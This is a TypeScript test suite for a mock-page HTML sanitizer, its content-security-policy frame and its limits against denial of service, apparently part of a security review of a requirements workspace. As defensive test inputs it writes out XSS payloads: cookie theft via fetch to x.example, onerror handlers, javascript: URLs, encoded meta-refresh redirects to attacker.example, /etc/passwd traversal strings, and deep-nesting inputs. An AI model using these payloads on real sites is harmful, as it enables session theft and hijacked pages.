import { createHash } from 'node:crypto'
import { compileLook, MOCK_HTML_MAX_BYTES, MOCK_RUNTIME, type MockShell } from '@yoda/shared'
import { describe, expect, it } from 'vitest'
import { parse } from 'parse5'
import { MOCK_BACKGROUND_MAX, MOCK_HAND_PER_KEY, MOCK_HAND_QUEUE_MAX, MOCK_HAND_TIMEOUT_MS, MOCK_QUEUE_MAX, MOCK_WORKER_TIMEOUT_MS, MOCK_WORKERS_MAX, mockWorkerLoad, sanitizeIsolated } from '../src/workspace/mock-isolated.js'
import { layoutCss, maskMockData, MOCK_CSP, mockTooComplex, MOCK_DEPTH_MAX, MOCK_RUNTIME_HASH, mockDataProblems, mockDocument, mockMarkupSafe, sanitizeMockHtml, storedMock, thaiIdValid } from '../src/workspace/mock.js'
import { inlinePrototypePage, protoPath } from '../src/workspace/screens.js'

/**
 * The mock screens' pages (1.93.0, requirements workspace §4.3): what the AI (or a runner's prototype) writes is
 * sanitized on the way in and again on the way out, then wrapped with a CSP that lets nothing load or connect and only
 * Yoda's own script run. These are the XSS and exfiltration cases the security review asked for.
 */
const page = (body: string, head = '') => storedMock(sanitizeMockHtml(`<!doctype html><html><head>${head}</head><body>${body}</body></html>`))
const bodyOf = (stored: string) => stored.slice(stored.indexOf('<body>') + 6, stored.lastIndexOf('</body>'))

describe('mock page sanitizer', () => {
  it('drops every script, handler and script URL', () => {
    const out = page(
      [
        '<script>fetch("https://x.example/?c="+document.cookie)</script>',
        '<img src="x" onerror="alert(1)">',
        '<a href="javascript:alert(1)">a</a>',
        '<a href="  JaVaScRiPt:alert(1)">b</a>',
        '<button onclick="alert(1)" formaction="https://x.example">c</button>',
        '<svg><script>alert(1)</script><a xlink:href="javascript:alert(1)"><text>t</text></a><animate attributeName="href" to="javascript:alert(1)"/></svg>',
        '<math><mi xlink:href="javascript:alert(1)">m</mi></math>',
        '<iframe src="https://x.example"></iframe><object data="x"></object><embed src="x">',
        '<form action="https://x.example"><input name="q" formaction="https://x.example"></form>',
        '<meta http-equiv="refresh" content="0;url=https://x.example">',
        '<base href="https://x.example/">',
        '<link rel="stylesheet" href="https://x.example/a.css">',
        '<template><script>alert(1)</script></template>',
        '<noscript><img src=x onerror=alert(1)></noscript>',
      ].join(''),
    )
    const lower = out.toLowerCase()
    for (const bad of ['<script', 'onerror', 'onclick', 'javascript:', '<iframe', '<object', '<embed', 'formaction', 'http-equiv', '<base', '<link', 'x.example', '<animate', '<template', '<noscript']) {
      expect(lower, bad).not.toContain(bad)
    }
  })

  it('keeps no outside URL: images only as data: pictures, CSS without imports, fonts or outside url()', () => {
    const out = page(
      '<img src="https://x.example/p.png"><img src="//x.example/p.png"><img src="data:image/png;base64,iVBORw0KGgo="><img srcset="https://x.example/a.png 2x">' +
        '<div style="background:url(https://x.example/a.png)">a</div><div style="background-image:url(&quot;https://x.example/b&quot;)">b</div>' +
        '<div style="background:url(\\68 ttps://x.example/c)">c</div><video poster="https://x.example/v.png"></video><audio src="https://x.example/a.mp3"></audio>',
      '<style>@import url(https://x.example/a.css); @font-face{font-family:x;src:url(https://x.example/f.woff)} .a{background:image-set("https://x.example/i.png" 1x)} .b{background:url(data:image/png;base64,AAAA)} .c::before{content:"ขั้นตอน: 1"}</style>',
    )
    expect(out).not.toContain('x.example')
    expect(out).not.toContain('@import')
    expect(out).not.toContain('@font-face')
    expect(out).toContain('data:image/png;base64,iVBORw0KGgo=')
    expect(out).toContain('url(data:image/png;base64,AAAA)')
    // Text in CSS stays.
    expect(out).toContain('content:"ขั้นตอน: 1"')
  })

  it('keeps the page: layout, forms as pictures, states and click-through', () => {
    const out = page('<header class="top"><h1>นัดของฉัน</h1></header><div data-state="list empty" data-goto="S-2"><button type="button">เลื่อนนัด</button><input type="date" value="2027-01-12"><select><option>a</option></select></div>')
    expect(bodyOf(out)).toContain('data-state="list empty"')
    expect(bodyOf(out)).toContain('data-goto="S-2"')
    expect(bodyOf(out)).toContain('<input type="date" value="2027-01-12">')
    // A goto that is not a screen key is dropped.
    expect(page('<div data-goto="javascript:alert(1)">x</div>')).not.toContain('data-goto')
  })

  it('sanitizing twice changes nothing (the page is cleaned again on the way out)', () => {
    const once = page('<div style="color:red" data-state="a"><b>x</b><img src="data:image/png;base64,AAAA" alt="a"></div>', '<style>.a{color:red}</style>')
    expect(storedMock(sanitizeMockHtml(once))).toBe(once)
  })

  // Security review of PR #181, B1: style text inside <svg> is markup, so a double-encoded tag survived two passes.
  it('B1: an encoded tag in svg style text never becomes an element, in any encoding or number of passes', () => {
    const payloads = [
      '<svg><style>&amp;lt;meta http-equiv="refresh" content="0;url=https://attacker.example/x"&amp;gt;</style></svg><p>hi</p>',
      '<svg><style>&lt;meta http-equiv="refresh" content="0;url=https://attacker.example/x"&gt;</style></svg><p>hi</p>',
      '<svg><style>&amp;amp;lt;meta http-equiv=refresh content="0;url=https://attacker.example/x"&amp;amp;gt;</style></svg><p>hi</p>',
      '<svg><style>&amp;lt;img src=x onerror=alert(1)&amp;gt;&amp;lt;a href="https://attacker.example"&amp;gt;a&amp;lt;/a&amp;gt;&amp;lt;form action="https://attacker.example"&amp;gt;</style></svg><p>hi</p>',
      '<svg><title>&amp;lt;meta http-equiv="refresh" content="0;url=https://attacker.example/x"&amp;gt;</title></svg><p>hi</p>',
      '<math><mtext><style>&amp;lt;meta http-equiv=refresh content="0;url=https://attacker.example/x"&amp;gt;</style></mtext></math><p>hi</p>',
      '<style>&lt;/style&gt;&lt;meta http-equiv=refresh content="0;url=https://attacker.example/x"&gt;</style><p>hi</p>',
    ]
    const tags = (html: string) => {
      const out: string[] = []
      const walk = (n: { nodeName: string; tagName?: string; childNodes?: unknown[] }) => {
        if (n.tagName) out.push(n.tagName.toLowerCase())
        for (const c of (n.childNodes ?? []) as (typeof n)[]) walk(c)
      }
      walk(parse(html) as unknown as { nodeName: string })
      return out
    }
    for (const p of payloads) {
      let html = page(p)
      // Stored, then framed (sanitized again), then once more: the same page each time (a fixed point).
      for (let i = 0; i < 3; i++) {
        const again = storedMock(sanitizeMockHtml(html))
        expect(again, p).toBe(html)
        html = again
      }
      expect(mockMarkupSafe(html), p).toBe(true)
      for (const t of tags(html)) expect(['html', 'head', 'body', 'p', 'svg', 'title', 'style'], `${p} → ${t}`).toContain(t)
      expect(html.toLowerCase(), p).not.toMatch(/<(?:meta|img|a|form)[\s>/]/)
      expect(html).toContain('<p>hi</p>')
    }
    // Style inside svg is dropped, and the page says so.
    expect(sanitizeMockHtml('<svg><style>.a{fill:red}</style><path d="M0 0"/></svg>').removed).toContain('<style> inside <svg>')
    // Valid CSS keeps working (child selectors use `>`); only `<` goes.
    expect(page('<p>x</p>', '<style>.a > .b{color:red}</style>')).toContain('.a > .b{color:red}')
  })

  it('the final check refuses markup with an element or attribute not on the lists', () => {
    expect(mockMarkupSafe('<html><body><p>ok</p><svg><path d="M0"/></svg></body></html>')).toBe(true)
    expect(mockMarkupSafe('<html><body><meta http-equiv="refresh" content="0"></body></html>')).toBe(false)
    expect(mockMarkupSafe('<html><body><svg><style>.a{}</style></svg></body></html>')).toBe(false)
    expect(mockMarkupSafe('<html><body><p onclick="x">a</p></body></html>')).toBe(false)
    expect(mockMarkupSafe('<html><body><img src="https://x.example/a.png"></body></html>')).toBe(false)
    expect(mockMarkupSafe('<html><body><img src="data:image/png;base64,AAAA"></body></html>')).toBe(true)
  })

  // Security re-review of PR #181, M3: parse5 is quadratic in the nesting depth (80 000 nested divs took 18 s).
  it('M3: refuses a page nested too deep or with too many tags before parsing it, at once', () => {
    const t0 = performance.now()
    expect(() => sanitizeMockHtml('<div>'.repeat(80_000))).toThrow('mock_too_complex')
    expect(() => sanitizeMockHtml('<div></x>'.repeat(80_000))).toThrow('mock_too_complex')
    expect(() => sanitizeMockHtml('<b id=1>'.repeat(240_000))).toThrow('mock_too_complex')
    expect(() => sanitizeMockHtml('<span>a</span>'.repeat(40_000))).toThrow('mock_too_complex')
    expect(performance.now() - t0).toBeLessThan(500)
    expect(mockTooComplex(`${'<div>'.repeat(MOCK_DEPTH_MAX)}${'</div>'.repeat(MOCK_DEPTH_MAX)}`)).toBe(false)
    expect(mockTooComplex('<div>'.repeat(MOCK_DEPTH_MAX + 1))).toBe(true)
    // Ordinary pages pass: unclosed rows and cells, list items and paragraphs, raw text with tags in it.
    expect(mockTooComplex(`<table>${'<tr><td>a<td>b'.repeat(3000)}</table><ul>${'<li>x'.repeat(3000)}</ul>${'<p>y'.repeat(3000)}<style>${'<div>'.repeat(5000)}</style>`)).toBe(false)
    // The worst cases that pass the caps parse fast.
    const t1 = performance.now()
    sanitizeMockHtml(`${'<b id=x>'.repeat(MOCK_DEPTH_MAX - 5)}${'<p>x'.repeat(9_000)}`)
    sanitizeMockHtml(`${'<div>'.repeat(MOCK_DEPTH_MAX - 1)}${'<span>a</span>'.repeat(14_000)}`)
    expect(performance.now() - t1).toBeLessThan(3_000)
  })

  it("M3: a runner's page is sanitized in a worker thread with a time limit", async () => {
    await expect(sanitizeIsolated('<html><body><p data-state="a">ok</p><script>alert(1)</script></body></html>')).resolves.toMatchObject({ body: '<p data-state="a">ok</p>', removed: ['scripts'] })
    await expect(sanitizeIsolated('<div>'.repeat(80_000))).rejects.toThrow('mock_too_complex')
    // A page still being parsed at the limit: the worker is ended, the page refused.
    await expect(sanitizeIsolated(`<p>${'<span>x</span>'.repeat(25_000)}</p>`, { timeoutMs: 1 })).rejects.toThrow('mock_timeout')
  }, 30_000)

  // Security re-review 2 of PR #181: the scan is one linear pass (M4) that the reviewer's inputs cannot slip past (L11).
  it('M4: the pre-parse scan is linear on the inputs that made it quadratic', () => {
    const pad = (x: string, len: number) => x + 'x'.repeat(Math.max(0, len - x.length))
    const big = MOCK_HTML_MAX_BYTES * 3
    for (const input of [
      pad('<style>a{}</style>'.repeat(14_900), big), // a raw-text tag per 18 bytes: no lower-casing of the rest per tag
      '<a '.repeat(big / 3), // tags that never end: no search to the end per tag
      '<a title="'.repeat(big / 10), // an attribute value that never ends
      '<!-- x -->'.repeat(big / 10), // comments
      '<!--'.repeat(big / 4), // a comment that never ends
      '<?x '.repeat(big / 4), // bogus comments that never end
    ]) {
      const t = performance.now()
      mockTooComplex(input)
      expect(performance.now() - t, input.slice(0, 20)).toBeLessThan(150)
    }
  })

  it('L11: svg title, script and style, an unterminated raw-text tag, or a tag in an attribute hide no nesting', () => {
    const deep = '<div>'.repeat(80_000)
    for (const input of [
      `<svg><title>${deep}`,
      `<svg><script>${deep}`,
      `<svg><style>${deep}`,
      `<math><mtext><style>${deep}`,
      `<style>${deep}`, // unterminated raw text: its tags still count
      `<textarea>${'<b>'.repeat(40_000)}`,
      `<div title="<style>">${deep}`,
      `<!-- <style> -->${deep}`,
      `<svg>${'<tr>'.repeat(1_000)}`, // in svg, a tr nests
      '<li><dd>'.repeat(1_000), // li and dd nest in each other
      '<rt>'.repeat(1_000), // outside ruby, rt nests
      '<div/>'.repeat(1_000), // in HTML, the slash does not close a div
      `<svg><div>${'<span/>'.repeat(1_000)}`, // div leaves svg: the spans nest
      `${'<div>'.repeat(150)}<script>${'</div>'.repeat(150)}</script>${'<div>'.repeat(150)}`, // end tags in script text close nothing
    ]) {
      const t = performance.now()
      expect(mockTooComplex(input), input.slice(0, 40)).toBe(true)
      expect(performance.now() - t).toBeLessThan(150)
    }
    // Ordinary markup still passes: svg icons of self-closed paths, a list, text with tags in a script.
    expect(mockTooComplex(`<svg>${'<path d="M0 0"/>'.repeat(5_000)}</svg><ul>${'<li>x<b>y</b>'.repeat(3_000)}</ul><script>${'"<div>"+'.repeat(1_000)}1</script>`)).toBe(false)
  })

  it('L12: at most two pages are sanitized at once; a view beyond the queue is refused as busy, a runner import waits', async () => {
    let most = 0
    const watch = setInterval(() => (most = Math.max(most, mockWorkerLoad().running)), 5)
    const pages = Array.from({ length: MOCK_QUEUE_MAX + MOCK_WORKERS_MAX }, (_, i) => sanitizeIsolated(`<p>${i}</p>`))
    await expect(sanitizeIsolated('<p>one more view</p>')).rejects.toThrow('mock_busy')
    const imported = sanitizeIsolated('<p>an import</p>', { wait: true })
    const done = await Promise.all(pages)
    clearInterval(watch)
    expect(done.map((d) => d.body)).toEqual(pages.map((_, i) => `<p>${i}</p>`))
    expect((await imported).body).toBe('<p>an import</p>')
    expect(most).toBeLessThanOrEqual(MOCK_WORKERS_MAX)
    expect(mockWorkerLoad()).toEqual({ running: 0, background: 0, waiting: 0, views: 0, hands: 0 })
    // A page too long for the sanitizer is refused before any worker starts.
    await expect(sanitizeIsolated('x'.repeat(MOCK_HTML_MAX_BYTES * 3 + 1))).rejects.toThrow('mock_too_large')
  }, 60_000)

  it('L13: imports and sketches hold at most one worker; a freed worker goes to a waiting view first', async () => {
    expect(MOCK_BACKGROUND_MAX).toBe(MOCK_WORKERS_MAX - 1)
    const done: string[] = []
    const heavy = (i: number) => `<div>${`<p>import ${i}<b>x</b></p>`.repeat(4_000)}</div>`
    // A hostile hand-back: three pages one after another (each would hold a worker up to the time limit).
    const imports = [0, 1, 2].map((i) => sanitizeIsolated(heavy(i), { wait: true }).then(() => done.push(`import${i}`)))
    expect(mockWorkerLoad()).toEqual({ running: 1, background: 1, waiting: 2, views: 0, hands: 0 })
    // A view still gets the other worker at once.
    const view1 = sanitizeIsolated('<p>view 1</p>').then(() => done.push('view1'))
    expect(mockWorkerLoad()).toEqual({ running: 2, background: 1, waiting: 2, views: 0, hands: 0 })
    // Another view waits, but ahead of the imports: it is not stuck behind the hand-back.
    const view2 = sanitizeIsolated('<p>view 2</p>').then(() => done.push('view2'))
    expect(mockWorkerLoad()).toEqual({ running: 2, background: 1, waiting: 3, views: 1, hands: 0 })
    await Promise.all([...imports, view1, view2])
    expect(done.indexOf('view2')).toBeLessThan(done.indexOf('import1'))
    expect(done.filter((d) => d.startsWith('import'))).toEqual(['import0', 'import1', 'import2'])
    expect(mockWorkerLoad()).toEqual({ running: 0, background: 0, waiting: 0, views: 0, hands: 0 })
  }, 60_000)

  it('#190 M1: hand saves wait behind every import and sketch, and only a few may wait: beyond that they are refused as busy', async () => {
    const done: string[] = []
    const heavy = (i: number) => `<div>${`<p>page ${i}<b>x</b></p>`.repeat(4_000)}</div>`
    // The background worker is busy with an import; a sketch waits.
    const imports = [0, 1].map((i) => sanitizeIsolated(heavy(i), { wait: true }).then(() => done.push(`import${i}`)))
    // Hand saves queue on their own, never ahead of the import or sketch already waiting.
    const hands = Array.from({ length: MOCK_HAND_QUEUE_MAX }, (_, i) => sanitizeIsolated(heavy(10 + i), { hand: true, handKey: `ws${i}` }).then(() => done.push(`hand${i}`)))
    expect(mockWorkerLoad()).toEqual({ running: 1, background: 1, waiting: 1 + MOCK_HAND_QUEUE_MAX, views: 0, hands: MOCK_HAND_QUEUE_MAX })
    // One more is refused at once: nothing more waits in memory.
    await expect(sanitizeIsolated('<p>one more</p>', { hand: true, handKey: 'ws-other' })).rejects.toThrow('mock_busy')
    // A runner import arriving later still goes before every waiting hand save, and is never refused.
    const late = sanitizeIsolated(heavy(2), { wait: true }).then(() => done.push('import2'))
    // Views keep their own worker.
    const view = sanitizeIsolated('<p>view</p>').then(() => done.push('view'))
    expect(mockWorkerLoad().running).toBe(2)
    await Promise.all([...imports, ...hands, late, view])
    expect(done.filter((d) => !d.startsWith('view')).slice(0, 3)).toEqual(['import0', 'import1', 'import2'])
    expect(done.filter((d) => d.startsWith('hand'))).toEqual(hands.map((_, i) => `hand${i}`))
    expect(mockWorkerLoad()).toEqual({ running: 0, background: 0, waiting: 0, views: 0, hands: 0 })
    // With nothing waiting, a hand save starts at once.
    expect((await sanitizeIsolated('<p>now</p>', { hand: true })).body).toBe('<p>now</p>')
  }, 60_000)

  it("#190 N1: one workspace's hand saves hold at most their share of the queue, and a hand save has a shorter time limit", async () => {
    expect(MOCK_HAND_PER_KEY).toBeLessThan(MOCK_HAND_QUEUE_MAX)
    const heavy = (i: number) => `<div>${`<p>page ${i}<b>x</b></p>`.repeat(4_000)}</div>`
    // One workspace's editors fill their share: the next save there is refused at once, another workspace still gets in.
    const mine = Array.from({ length: MOCK_HAND_PER_KEY }, (_, i) => sanitizeIsolated(heavy(i), { hand: true, handKey: 'ws-a' }))
    await expect(sanitizeIsolated('<p>a third</p>', { hand: true, handKey: 'ws-a' })).rejects.toThrow('mock_busy')
    const theirs = sanitizeIsolated('<p>other workspace</p>', { hand: true, handKey: 'ws-b' })
    await Promise.all(mine)
    expect((await theirs).body).toBe('<p>other workspace</p>')
    // The share is given back when the saves end (refused or not).
    expect((await sanitizeIsolated('<p>again</p>', { hand: true, handKey: 'ws-a' })).body).toBe('<p>again</p>')
    await expect(sanitizeIsolated(`<p>${'<span>x</span>'.repeat(25_000)}</p>`, { hand: true, handKey: 'ws-a', timeoutMs: 1 })).rejects.toThrow('mock_timeout')
    await expect(sanitizeIsolated('<p>after a timeout</p>', { hand: true, handKey: 'ws-a' })).resolves.toMatchObject({ body: '<p>after a timeout</p>' })
    expect(mockWorkerLoad()).toEqual({ running: 0, background: 0, waiting: 0, views: 0, hands: 0 })
    // The shorter limit still keeps a page the editor makes, up to the size core keeps (a 390 KB page of cards).
    expect(MOCK_HAND_TIMEOUT_MS).toBeLessThan(MOCK_WORKER_TIMEOUT_MS)
    const card = '<div class="card" style="width:320px;max-width:100%"><h3>นัดตรวจ</h3><p>วันที่ 12 ม.ค. เวลา 09:00</p><label>หมายเหตุ<input placeholder="พิมพ์"></label><button data-goto="S-2">เลื่อน</button></div>'
    const big = `<!doctype html><html><head><style>.card{border:1px solid #ccc;padding:8px}</style></head><body><main>${card.repeat(Math.floor((390 * 1024) / Buffer.byteLength(card)))}</main></body></html>`
    expect(Buffer.byteLength(big)).toBeGreaterThan(380 * 1024)
    const t0 = Date.now()
    await expect(sanitizeIsolated(big, { hand: true, handKey: 'ws-a' })).resolves.toMatchObject({ removed: [] })
    expect(Date.now() - t0).toBeLessThan(MOCK_HAND_TIMEOUT_MS)
  }, 60_000)

  it("M4: a view sanitizes in the worker, never on core's event loop, and once per page", async () => {
    // The reviewer's page: 14 000 body styles that pass the import and are kept.
    const stored = page(`${'<style>a{}</style>'.repeat(14_000)}<p>ok</p>`)
    let gap = 0
    let last = performance.now()
    const tick = setInterval(() => {
      const now = performance.now()
      gap = Math.max(gap, now - last)
      last = now
    }, 5)
    const t = performance.now()
    const first = await mockDocument(stored)
    const firstMs = performance.now() - t
    clearInterval(tick)
    expect(first).toContain('\\u003cp\\u003eok\\u003c/p\\u003e')
    expect(gap).toBeLessThan(150)
    const t2 = performance.now()
    expect(await mockDocument(stored)).toBe(first)
    expect(performance.now() - t2).toBeLessThan(Math.max(50, firstMs / 4))
  }, 30_000)

  it('refuses a page over the size cap', () => {
    expect(() => page('x'.repeat(MOCK_HTML_MAX_BYTES + 10))).toThrow('mock_too_large')
  })
})

describe('the frame document', () => {
  it('puts the CSP first, allows only the runtime by hash and nothing to load or connect', async () => {
    expect(MOCK_RUNTIME_HASH).toBe(`sha256-${createHash('sha256').update(MOCK_RUNTIME, 'utf8').digest('base64')}`)
    for (const d of ["default-src 'none'", `script-src '${MOCK_RUNTIME_HASH}'`, "connect-src 'none'", 'img-src data:', "form-action 'none'", "base-uri 'none'", "frame-src 'none'"]) expect(MOCK_CSP).toContain(d)
    expect(MOCK_CSP).not.toContain('unsafe-eval')
    expect(MOCK_CSP).not.toMatch(/script-src[^;]*unsafe-inline/)
    const doc = await mockDocument(page('<p>x</p>'), { state: 'list"><script>alert(1)</script>' })
    const head = doc.slice(0, doc.indexOf('<meta charset'))
    expect(head).toContain('<meta http-equiv="Content-Security-Policy"')
    expect(head.indexOf('Content-Security-Policy')).toBeLessThan(200)
    // One script that runs: Yoda's, last in the body. The page is only JSON data before it (never markup).
    expect(doc.match(/<script>/g)).toHaveLength(1)
    expect(doc).toContain(`<script>${MOCK_RUNTIME}</script></body></html>`)
    expect(doc).toMatch(/<body><script type="application\/json" id="yoda-page">\{"head":"","body":"\\u003cp\\u003ex\\u003c\/p\\u003e"\}<\/script><script>/)
    // The state is a bare id.
    expect(doc).toContain('data-yoda-state="listscriptalert1script"')
  })

  it('re-sanitizes a stored page edited in the database', async () => {
    const doc = await mockDocument('<html><head><script>alert(1)</script></head><body><img src=x onerror=alert(1)><p>ok</p></body></html>')
    expect(doc.match(/<script>/g)).toHaveLength(1)
    expect(doc).not.toContain('onerror')
    expect(doc).toContain('\\u003cp\\u003eok\\u003c/p\\u003e')
    // Nothing of the page is markup in the frame document: no `<` between the JSON script's tags.
    const json = doc.slice(doc.indexOf('id="yoda-page">') + 15, doc.indexOf('</script>'))
    expect(json).not.toContain('<')
    expect(JSON.parse(json)).toMatchObject({ body: expect.stringContaining('<p>ok</p>') })
  })
})

describe('made-up data in a page', () => {
  it("knows a Thai national id's check digit", () => {
    expect(thaiIdValid('1101700207366')).toBe(true)
    expect(thaiIdValid('1101700207367')).toBe(false)
  })

  it('finds ids, hospital numbers and the project people’s contacts; masks them', () => {
    const html = page('<p>เลขบัตร 1-1017-00207-36-6 HN 6512345 โทร 081-234-5678 อีเมล somchai@hospital.example หมายเลข 1101700207367</p>')
    const problems = mockDataProblems(html, { emails: ['somchai@hospital.example'], phones: ['0812345678'] })
    expect(problems.map((p) => p.kind).sort()).toEqual(['email', 'hospital_number', 'national_id', 'phone'])
    const masked = maskMockData(html, problems)
    expect(mockDataProblems(masked, { emails: ['somchai@hospital.example'], phones: ['0812345678'] })).toEqual([])
    // A number whose check digit fails is not a national id.
    expect(masked).toContain('1101700207367')
  })
})

describe("a runner's prototype as a stored page", () => {
  it('resolves only paths inside the prototype', () => {
    expect(protoPath('prototype/pages/a.html', '../img/x.png')).toBe('prototype/img/x.png')
    expect(protoPath('prototype/a.html', 'https://x.example/a.png')).toBeNull()
    expect(protoPath('prototype/a.html', '//x.example/a.png')).toBeNull()
    expect(protoPath('prototype/a.html', '/etc/passwd')).toBeNull()
    expect(protoPath('prototype/a.html', '../../../../etc/passwd')).toBeNull()
  })

  it('inlines its own CSS and pictures, and nothing from outside', () => {
    const enc = (s: string) => new TextEncoder().encode(s)
    const files = new Map<string, Uint8Array>([
      ['prototype/index.html', enc('<html><head><link rel="stylesheet" href="app.css"><link rel="stylesheet" href="https://x.example/a.css"><script src="app.js"></script></head><body><img src="img/a.png"><img src="https://x.example/b.png"></body></html>')],
      ['prototype/app.css', enc('.a{color:red}')],
      ['prototype/app.js', enc('fetch("https://x.example")')],
      ['prototype/img/a.png', new Uint8Array([0x89, 0x50, 0x4e, 0x47])],
    ])
    const stored = storedMock(sanitizeMockHtml(inlinePrototypePage(files, 'prototype/index.html')))
    expect(stored).toContain('.a{color:red}')
    expect(stored).toContain('src="data:image/png;base64,')
    expect(stored).not.toContain('x.example')
    expect(stored).not.toContain('<script')
  })
})

describe("a page in Yoda's look (docs/design/mockup-realism.md)", () => {
  const shell: MockShell = { kind: 'sidebar', brand: 'Clinic', menu: [{ label: 'Visits' }, { label: 'Results' }] }
  const kit = (body: string, active = 'Visits') => sanitizeMockHtml(body, { compose: { shell, title: 'My visits', active } })

  it('takes out every look the AI brings, keeps the layout, and says so', () => {
    const s = kit('<style>.y-btn{background:red}</style><div class="y-card" style="display:grid;gap:8px;background:#f00;color:red;font-family:Comic Sans;border-radius:9px;box-shadow:0 0 9px red"><svg viewBox="0 0 9 9"><path d="M0 0h9" fill="#f00" stroke="red"/><path d="M0 9h9" fill="none"/></svg></div>')
    const out = storedMock(s)
    expect(out).not.toMatch(/<style|#f00|red|Comic|radius|shadow/)
    expect(out).toContain('style="display: grid; gap: 8px;"')
    expect(out).toContain('fill="currentColor"')
    expect(out).toContain('fill="none"')
    expect(s.removed).toContain('colours and styles')
    expect(kit('<div class="y-card" style="display:flex">a</div>').removed).toEqual([])
  })

  it.each([
    'position:fixed;inset:0', 'margin:-100px', 'margin:0 -4px', 'width:calc(1px - 900px)', 'margin-top:calc(-1 * 40px)', 'transform:translate(9px)', 'z-index:9', 'opacity:0', 'outline:1px solid', 'width:var(--x)', 'filter:invert(1)', 'grid-area:"a"', 'display:grid}body{color:red', 'content:"x"', '--c:red', 'background-image:url(https://x.example)', 'width:env(x)',
  ])('layout only: %s says nothing', (css) => {
    expect(layoutCss(css)).not.toMatch(/position|inset|-\s*\d|transform|z-index|opacity|outline|var|filter|"|red|content|url|env/)
  })

  it('puts the shell around the page once, and the AI cannot draw or fake one', () => {
    const s = kit('<main class="y-content"><nav class="y-nav y-row"><a class="y-menu-item is-on">Fake</a></nav><h1>Visits</h1></main>')
    expect(s.body.match(/y-nav/g)).toHaveLength(1)
    expect(s.body.match(/<main/g)).toHaveLength(1)
    expect(s.body).toContain('<a class="y-menu-item is-on">Visits</a>')
    expect(s.body).toContain('<header class="y-bar">My visits</header>')
    // Closing tags of its own do not get content out of the shell's main part.
    const out = kit('</main></div></div><p>late</p>').body
    expect(out.indexOf('late')).toBeLessThan(out.indexOf('</main>'))
  })

  it('is as safe as any page, and stays the same when sanitized again', () => {
    const s = kit('<img src=x onerror=alert(1)><script>alert(1)</script><a href="https://x.example">a</a><svg><style><img src=x onerror=alert(1)></style></svg><iframe src="https://x.example"></iframe><button class="y-btn" data-goto="S-2">ok</button>')
    const out = storedMock(s)
    expect(out).not.toMatch(/<script|onerror|x\.example|<iframe/)
    expect(mockMarkupSafe(out)).toBe(true)
    const again = sanitizeMockHtml(out, {})
    expect(again.body).toBe(s.body)
    expect(again.removed).toEqual([])
  })

  it('shows the kept look in the frame, and an older page exactly as before', async () => {
    const { css } = compileLook(null)
    const stored = storedMock(kit('<p>hi</p>'))
    const doc = await mockDocument(stored, { look: { css } })
    expect(doc).toContain(css)
    expect(doc.match(/<script>/g)).toHaveLength(1)
    expect(doc).toContain(MOCK_CSP)
    const old = page('<div style="color:#f00" class="a">x</div>', '<style>.a{background:#00f}</style>')
    const before = await mockDocument(old)
    expect(await mockDocument(old, { look: null })).toBe(before)
    expect(before).toContain('#00f')
    expect(before).not.toContain('.y-btn')
  })
})
